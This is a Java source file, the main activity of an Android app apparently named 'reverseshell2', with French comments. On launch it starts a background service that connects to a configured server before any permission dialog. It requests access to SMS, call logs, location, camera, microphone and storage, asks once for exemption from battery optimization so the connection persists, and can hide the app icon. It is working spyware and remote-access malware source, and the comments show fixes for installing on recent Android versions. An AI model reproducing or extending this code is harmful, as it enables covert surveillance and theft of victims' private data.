package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;

import java.util.ArrayList;
import java.util.List;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";
    private PowerManager.WakeLock mWakeLock = null;

    private static final int REQ_PERMISSIONS = 101;
    private static final int REQ_BATTERY = 102;
    private static final String PREFS_NAME = "ebola_prefs";
    private static final String KEY_PERMS_ASKED = "runtime_perms_asked";
    private static final String KEY_BATTERY_ASKED = "battery_opt_asked";
    private boolean serviceStarted = false;
    private boolean finishedAfterStart = false;

    // [FIX] targetSdk 24 (requis pour installer sur Android 14/15/16) : les
    // permissions dangereuses doivent etre accordees a l'execution. Elles sont
    // demandees au premier lancement uniquement (flag persistant) ; le service
    // de fond (et donc la connexion au serveur) demarre immediatement sans
    // attendre les dialogues, et un relancement ne redemande plus les
    // permissions deja refusees/accordees.
    private static final String[] DANGEROUS_PERMISSIONS = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);

        // [FIX] demarre mainService tout de suite : la connexion ne depend plus
        // de la reponse aux dialogues de permissions.
        startServiceNow();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            List<String> missing = new ArrayList<>();
            for (String perm : DANGEROUS_PERMISSIONS) {
                if (ContextCompat.checkSelfPermission(this, perm)
                        != PackageManager.PERMISSION_GRANTED) {
                    missing.add(perm);
                }
            }
            if (!missing.isEmpty()) {
                SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                boolean alreadyAsked = prefs.getBoolean(KEY_PERMS_ASKED, false);
                if (!alreadyAsked) {
                    try {
                        prefs.edit().putBoolean(KEY_PERMS_ASKED, true).apply();
                        ActivityCompat.requestPermissions(this,
                                missing.toArray(new String[0]), REQ_PERMISSIONS);
                        return;
                    } catch (Throwable t) {
                        Log.e(TAG, "requestPermissions error", t);
                    }
                } else {
                    Log.w(TAG, "Permissions manquantes (deja demandees au premier lancement, " +
                            "non redemandees automatiquement) : " + missing);
                }
            }
        }
        maybeAskBatteryOptimization();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMISSIONS) {
            maybeAskBatteryOptimization();
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_BATTERY) {
            finishAfterStart();
        }
    }

    /**
     * [FIX] demande UNE SEULE FOIS (au premier lancement) l'exemption
     * d'optimisation batterie (Doze / App Standby), indispensable pour que la
     * connexion survive a la veille sur Android 6+. Les lancements suivants ne
     * redemandent rien.
     */
    private void maybeAskBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            try {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())
                        && !prefs.getBoolean(KEY_BATTERY_ASKED, false)) {
                    prefs.edit().putBoolean(KEY_BATTERY_ASKED, true).apply();
                    Intent intent = new Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            Uri.parse("package:" + getPackageName()));
                    startActivityForResult(intent, REQ_BATTERY);
                    return;
                }
            } catch (Throwable t) {
                Log.w(TAG, "Demande exemption batterie impossible", t);
            }
        }
        finishAfterStart();
    }

    /** Lance mainService (foreground) une seule fois. */
    private void startServiceNow() {
        if (serviceStarted) {
            return;
        }
        serviceStarted = true;
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
            try {
                context.startService(serviceIntent);
            } catch (Throwable t2) {
                Log.e(TAG, "startService error", t2);
            }
        }
    }

    /** Masque l'icone si configure puis ferme l'activite sans animation. */
    private void finishAfterStart() {
        if (finishedAfterStart) {
            return;
        }
        finishedAfterStart = true;
        startServiceNow();
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        }
        finish();
        overridePendingTransition(0, 0);
    }

    @Override
    protected void onDestroy() {
        // Si l'activite est fermee sans reponse (bouton retour...), le service
        // demarre quand meme pour ne pas laisser l'app inactive.
        if (!serviceStarted) {
            startServiceNow();
        }
        super.onDestroy();
    }
}
